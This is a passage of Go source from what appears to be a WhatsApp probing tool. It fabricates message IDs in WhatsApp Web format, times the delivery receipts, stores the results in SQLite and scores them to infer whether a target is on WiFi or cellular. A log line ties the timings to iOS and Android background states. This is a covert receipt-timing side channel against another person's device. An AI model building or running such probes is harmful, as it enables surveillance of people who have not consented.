		cellScore += 3
		networkReason += "Wide spread; "
	} else if spread > 500.0 {
		cellScore += 1
	}
	
	// Signal 3: Minimum RTT (fast floor = good connection)
	if minVal < 150.0 {
		wifiScore += 2
		networkReason += fmt.Sprintf("Fast floor %.0fms; ", minVal)
	} else if minVal > 400.0 {
		cellScore += 2
		networkReason += fmt.Sprintf("Slow floor %.0fms; ", minVal)
	}
	
	// Signal 4: CV as tiebreaker
	if cv < 25.0 {
		wifiScore += 1
	} else if cv > 60.0 {
		cellScore += 1
	}
	
	// Determine result
	if wifiScore > cellScore+2 {
		networkType = "📶 WiFi (Strong)"
	} else if wifiScore > cellScore {
		networkType = "📶 WiFi / 5G"
	} else if cellScore > wifiScore+2 {
		networkType = "📡 Cellular (4G/LTE)"
	} else if cellScore > wifiScore {
		networkType = "📡 Cellular / Weak WiFi"
	} else {
		networkType = "📶📡 Mixed / Unstable"
	}
	
	// Add scores to reason
	networkReason += fmt.Sprintf("[WiFi:%d Cell:%d]", wifiScore, cellScore)
	
	s.log("🌐 NETWORK TYPE")
	s.log("   Result: %s", networkType)
	s.log("   Reason: %s", networkReason)
	
	// CONFIDENCE
	confidence := 100.0
	confidenceFactors := []string{}
	
	if len(rtts) < 5 {
		confidence -= 30.0
		confidenceFactors = append(confidenceFactors, "Very low sample count")
	} else if len(rtts) < 10 {
		confidence -= 15.0
		confidenceFactors = append(confidenceFactors, "Low sample count")
	}
	
	if lossPct > 20.0 {
		confidence -= 25.0
		confidenceFactors = append(confidenceFactors, fmt.Sprintf("High loss %.0f%%", lossPct))
	} else if lossPct > 5.0 {
		confidence -= 10.0
		confidenceFactors = append(confidenceFactors, fmt.Sprintf("Moderate loss %.0f%%", lossPct))
	}
	
	confidence = (confidence + osConfidence) / 2.0
	
	if cv > 80.0 || cv < 15.0 {
		confidence += 5.0
		confidenceFactors = append(confidenceFactors, "Clear pattern")
	} else if cv > 40.0 && cv < 60.0 {
		confidence -= 10.0
		confidenceFactors = append(confidenceFactors, "Ambiguous pattern")
	}
	
	if confidence < 0 { confidence = 0 }
	if confidence > 100 { confidence = 100 }
	
	confidenceEmoji := "🟢"
	if confidence < 70 { confidenceEmoji = "🟡" }
	if confidence < 50 { confidenceEmoji = "🔴" }
	
	s.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
	s.log("%s CONFIDENCE: %.0f%%", confidenceEmoji, confidence)
	if len(confidenceFactors) > 0 {
		s.log("   Factors: %s", strings.Join(confidenceFactors, ", "))
	}
	s.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
	s.log("📚 RESEARCH: iOS 800-1000ms APNS | Android <400ms fg / >1200ms Doze")
	s.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
}

// ---------------- Internals ----------------

func initProbeDB(path string) (*sql.DB, error) {
	// Enable WAL mode and Timeout to fix concurrency locks (30s timeout)
	dsn := fmt.Sprintf("file:%s?_pragma=busy_timeout(30000)&_pragma=journal_mode=WAL", path)
	db, err := sql.Open("sqlite", dsn)
	if err != nil {
		return nil, err
	}
	// Create table if not exists
	_, err = db.Exec(`
	CREATE TABLE IF NOT EXISTS probes (
	  id INTEGER PRIMARY KEY AUTOINCREMENT,
	  probe_id INTEGER NOT NULL,
	  action TEXT NOT NULL,
	  msg_id TEXT NOT NULL,
	  send_ts_ns INTEGER NOT NULL,
	  receipt_ts_ns INTEGER NOT NULL,
	  receipt_type TEXT NOT NULL
	);`)
	return db, err
}

func generateFakeMessageID() string {
	bytes := make([]byte, 16)
	rand.Read(bytes)
	// 3EB0 prefix is standard for WhatsApp Web generated IDs
	return "3EB0" + hex.EncodeToString(bytes)[4:]
}

func (pr *ProbeRecorder) RegisterSend(msgID types.MessageID, action string, t time.Time, probeID int64) {
	pr.mu.Lock()
	defer pr.mu.Unlock()
	pr.sent[string(msgID)] = ProbeInfo{
		ProbeID:   probeID,
		Action:    action,
		SendTime:  t, // Store time.Time directly for monotonic clock
		MessageID: string(msgID),
	}
}

func (pr *ProbeRecorder) HandleReceipt(rcpt *events.Receipt) {
	for _, msgID := range rcpt.MessageIDs {
		idStr := string(msgID)
		pr.mu.Lock()
		info, ok := pr.sent[idStr]
		if ok {
			// Delete from map to prevent memory leak
			delete(pr.sent, idStr)
		}
		pr.mu.Unlock()

		if ok {
			// Use monotonic clock for accurate RTT
			rtt := time.Since(info.SendTime)
			rttMs := float64(rtt.Nanoseconds()) / 1e6
			receiptNS := time.Now().UnixNano()
			
			// Use async channel write (no mutex, serialized by dbWriterLoop)
			pr.WriteAsync(`UPDATE probes SET receipt_ts_ns=?, receipt_type=? WHERE id=?`, receiptNS, fmt.Sprint(rcpt.Type), info.ProbeID)
			
			pr.log("Received Receipt: Type=%v RTT=%.2fms", rcpt.Type, rttMs)
	}
}
}
